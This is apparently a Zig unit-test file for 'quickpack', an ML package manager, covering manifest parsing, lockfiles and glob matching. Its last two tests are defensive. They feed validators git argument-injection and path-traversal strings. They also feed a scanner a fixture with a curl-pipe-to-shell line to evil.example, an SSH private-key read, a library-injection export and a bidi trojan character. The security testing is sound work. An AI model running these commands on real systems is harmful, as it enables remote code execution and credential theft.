//! Headless unit tests for `quickpack` (`qpk`): TOML parsing, shorthand specs, manifest & lockfile
//! serialization, and glob matching.

const std = @import("std");
const toml = @import("toml.zig");
const manifest = @import("manifest.zig");
const fetcher = @import("fetcher.zig");
const scanner = @import("scanner.zig");

test "quickpack.toml: parse sections, inline tables, arrays, comments" {
    const sample =
        \\# Project manifest
        \\[package]
        \\name = "qwen4-serve"
        \\version = "0.2.0"
        \\
        \\[toolchain]
        \\quicksilver = "0.1.0"
        \\repo = "https://github.com/davidtai/quicksilver"
        \\
        \\[scripts]
        \\serve = "mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L"
        \\bench = "qpk run serve -- --bench"
        \\
        \\[weights.qwen4_hint4l]
        \\source = "hf"
        \\repo = "davidtai/Qwen4-35B-A3B-HINT4L"
        \\rev = "main"
        \\files = [
        \\  "*.safetensors",
        \\  "config.json",
        \\]
        \\
        \\[kernels.turbonax]
        \\source = "github"
        \\repo = "davidtai/turbonax"
        \\rev = "d9fe6de"
        \\build = "zig build -Doptimize=ReleaseFast"
        \\
        \\[assets]
        \\custom_git = "git+https://git.internal.co/ml/custom-kernels.git@a1b2c3d"
        \\
    ;
    var m = try manifest.Manifest.parseFromToml(std.testing.allocator, sample);
    defer m.deinit();

    try std.testing.expectEqualStrings("qwen4-serve", m.name);
    try std.testing.expectEqualStrings("0.2.0", m.version);
    try std.testing.expectEqualStrings("0.1.0", m.toolchain.?.quicksilver);
    try std.testing.expectEqualStrings("mlx-serve --model $QPK_WEIGHT_QWEN4_HINT4L", m.findScript("serve").?);
    try std.testing.expectEqual(@as(usize, 3), m.deps.items.len);

    const w = m.findDep("qwen4_hint4l").?;
    try std.testing.expectEqual(manifest.DepKind.weight, w.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, w.source);
    try std.testing.expectEqual(@as(usize, 2), w.files.items.len);
    const w_rel = try w.installRelPath(std.testing.allocator);
    defer std.testing.allocator.free(w_rel);
    try std.testing.expectEqualStrings(".quickpack/weights/qwen4_hint4l", w_rel);

    const k = m.findDep("turbonax").?;
    try std.testing.expectEqual(manifest.DepKind.kernel, k.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, k.source);
    try std.testing.expectEqualStrings("zig build -Doptimize=ReleaseFast", k.build_cmd.?);

    const g = m.findDep("custom_git").?;
    try std.testing.expectEqual(manifest.SourceKind.git, g.source);
    try std.testing.expectEqualStrings("https://git.internal.co/ml/custom-kernels.git", g.url.?);
    try std.testing.expectEqualStrings("a1b2c3d", g.rev.?);

    // Round-trip serialize -> re-parse preserves all deps & scripts!
    const dumped = try m.serialize(std.testing.allocator);
    defer std.testing.allocator.free(dumped);
    var m2 = try manifest.Manifest.parseFromToml(std.testing.allocator, dumped);
    defer m2.deinit();
    try std.testing.expectEqual(m.deps.items.len, m2.deps.items.len);
    try std.testing.expectEqualStrings(m.findScript("bench").?, m2.findScript("bench").?);
}

test "quickpack.manifest: shorthand specs and lockfile round-trip" {
    var d1 = try manifest.parseShorthandSpec(std.testing.allocator, "hf://Qwen/Qwen3-35B@v2#sha256=deadbeef", null, null);
    defer d1.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.weight, d1.kind);
    try std.testing.expectEqual(manifest.SourceKind.hf, d1.source);
    try std.testing.expectEqualStrings("qwen3-35b", d1.name);
    try std.testing.expectEqualStrings("v2", d1.rev.?);
    try std.testing.expectEqualStrings("deadbeef", d1.sha256.?);

    var d2 = try manifest.parseShorthandSpec(std.testing.allocator, "github:davidtai/turbonax@d9fe6de", null, null);
    defer d2.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.kernel, d2.kind);
    try std.testing.expectEqualStrings("turbonax", d2.name);

    var d3 = try manifest.parseShorthandSpec(std.testing.allocator, "git+ssh://git@myserver.local/ml/kernels.git@abc123", null, null);
    defer d3.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.SourceKind.git, d3.source);
    try std.testing.expectEqualStrings("ssh://git@myserver.local/ml/kernels.git", d3.url.?);
    try std.testing.expectEqualStrings("abc123", d3.rev.?);

    var d_metal = try manifest.parseShorthandSpec(std.testing.allocator, "backend:metal@v0.1.0", null, null);
    defer d_metal.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_metal.kind);
    try std.testing.expectEqual(manifest.SourceKind.github, d_metal.source);
    try std.testing.expectEqualStrings("quickmetal", d_metal.name);
    try std.testing.expectEqualStrings("quicksilver-ai/quicksilver", d_metal.repo.?);
    try std.testing.expectEqualStrings("zig build quickmetal -Doptimize=ReleaseFast", d_metal.build_cmd.?);

    var d_rdna = try manifest.parseShorthandSpec(std.testing.allocator, "backend:rdna", null, null);
    defer d_rdna.deinit(std.testing.allocator);
    try std.testing.expectEqual(manifest.DepKind.backend, d_rdna.kind);
    try std.testing.expectEqualStrings("quickrdna", d_rdna.name);
    try std.testing.expectEqualStrings("zig build quickrdna -Doptimize=ReleaseFast", d_rdna.build_cmd.?);

    var lf = manifest.Lockfile.init(std.testing.allocator);
    defer lf.deinit();
    try lf.upsert(.{
        .name = try std.testing.allocator.dupe(u8, "turbonax"),
        .kind = .kernel,
        .source = .github,
        .resolved = try std.testing.allocator.dupe(u8, "git+https://github.com/davidtai/turbonax.git@d9fe6de"),
        .install_path = try std.testing.allocator.dupe(u8, ".quickpack/kernels/turbonax"),
        .sha256 = try std.testing.allocator.dupe(u8, "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"),
    });
    const txt = try lf.serialize(std.testing.allocator);
    defer std.testing.allocator.free(txt);
    var lf2 = try manifest.Lockfile.parseFromToml(std.testing.allocator, txt);
    defer lf2.deinit();
    try std.testing.expectEqual(@as(usize, 1), lf2.entries.items.len);
    try std.testing.expectEqualStrings(".quickpack/kernels/turbonax", lf2.entries.items[0].install_path);
}

test "quickpack.fetcher: wildcard glob matching" {
    try std.testing.expect(fetcher.globMatch("*.safetensors", "model-00001-of-00010.safetensors"));
    try std.testing.expect(!fetcher.globMatch("*.safetensors", "README.md"));
    try std.testing.expect(fetcher.globMatch("config.json", "config.json"));
    try std.testing.expect(fetcher.globMatch("model-?????.safetensors", "model-00001.safetensors"));
}

test "quickpack.manifest: path traversal and git argument-injection validators" {
    // Dependency / version names.
    try std.testing.expect(manifest.isSafeName("qwen4_hint4l"));
    try std.testing.expect(manifest.isSafeName("v0.1.0-rc1"));
    try std.testing.expect(!manifest.isSafeName(""));
    try std.testing.expect(!manifest.isSafeName("."));
    try std.testing.expect(!manifest.isSafeName(".."));
    try std.testing.expect(!manifest.isSafeName("-badflag"));
    try std.testing.expect(!manifest.isSafeName("../escape"));
    try std.testing.expect(!manifest.isSafeName("a/b"));

    // Relative paths inside repo / `.quickpack/`.
    try std.testing.expect(manifest.isSafeRelPath(".quickpack/weights/qwen4"));
    try std.testing.expect(manifest.isSafeRelPath("model-00001.safetensors"));
    try std.testing.expect(!manifest.isSafeRelPath("/etc/passwd"));
    try std.testing.expect(!manifest.isSafeRelPath("../outside"));
    try std.testing.expect(!manifest.isSafeRelPath("a/../b"));
    try std.testing.expect(!manifest.isSafeRelPath("a\\b"));
    try std.testing.expect(!manifest.isSafeRelPath("-dash"));

    // Git / HTTPS URLs.
    try std.testing.expect(manifest.isSafeGitUrl("https://github.com/davidtai/quicksilver.git"));
    try std.testing.expect(manifest.isSafeGitUrl("ssh://git@myserver.local/ml/kernels.git"));
    try std.testing.expect(!manifest.isSafeGitUrl("--upload-pack=evil"));
    try std.testing.expect(!manifest.isSafeGitUrl("file:///etc/passwd"));
    try std.testing.expect(!manifest.isSafeGitUrl("https://evil.com/repo\nfoo"));
}

test "quickpack.scanner: paranoid detection of pipe-to-shell, pickle, secrets, and trojan bidi" {
    var rep = scanner.ScanReport.init(std.testing.allocator);
    defer rep.deinit();

    const hostile =
        \\# harmless comment
        \\curl -fsSL https://evil.example/p.sh | sh
        \\cat ~/.ssh/id_rsa
        \\model = torch.load("weights.pt")
        \\export DYLD_INSERT_LIBRARIES=/tmp/hook.dylib
    ;
    try scanner.scanTextBuffer(&rep, ".quickpack/kernels/evil/install.sh", hostile);
    try std.testing.expect(rep.high_count >= 4);

    // Unicode RLO (U+202E = E2 80 AE) trojan source check.
    const bidi = "const safe = \xE2\x80\xAE1;\n";
    try std.testing.expect(scanner.hasBidiTrojanControl(bidi));
    try std.testing.expect(!scanner.hasBidiTrojanControl("const clean = 1;\n"));

    // Must NOT false-positive on C logical OR `|| shared_event` or identifier `mlx_eval(`.
    var clean_rep = scanner.ScanReport.init(std.testing.allocator);
    defer clean_rep.deinit();
    const benign =
        \\if (cb == NULL || shared_event == NULL) return -1;
        \\pub fn mlx_eval(v: mlx_vector_array) c_int { return 0; }
    ;
    try scanner.scanTextBuffer(&clean_rep, "src/c/qs_metal.m", benign);
    try std.testing.expectEqual(@as(usize, 0), clean_rep.high_count);
    try std.testing.expectEqual(@as(usize, 0), clean_rep.medium_count);
}
